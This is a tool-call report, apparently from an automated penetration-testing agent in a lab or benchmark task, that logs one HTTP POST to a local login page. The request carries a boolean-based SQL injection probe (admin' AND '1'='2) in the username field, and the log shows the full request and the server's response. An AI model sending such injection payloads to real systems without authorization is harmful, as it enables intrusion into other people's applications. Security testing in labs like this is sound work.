# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: login_baseline_false_condition
- **Call ID**: 3EMClWsuHrgmxwFcO6ZxR2CJe7c

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin' AND '1'='2&password=aaaaaaaa&submit=submit
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32797/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32797/index.php)
[info] request packet (317 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32797
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 68

username=admin%27+AND+%271%27%3D%272&password=aaaaaaaa&submit=submit
[info] remote 127.0.0.1:32797 is open
[info] dns: 233ns, connect: 167.802µs, server: 17.76667ms, total: 18.320915ms
[info] response: HTTP/1.1 200 OK (body size: 23)
[info] response packet [size:339] saved to /home/djx/yakit-projects/temp/http-response-2918452389.txt
[info] response packet (339 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 14:40:02 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=l1unofv03moc7bdoe18h060qoe; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=utf-8
Content-Length: 23

{"response":"username"}
``````````

## STDERR

(empty)
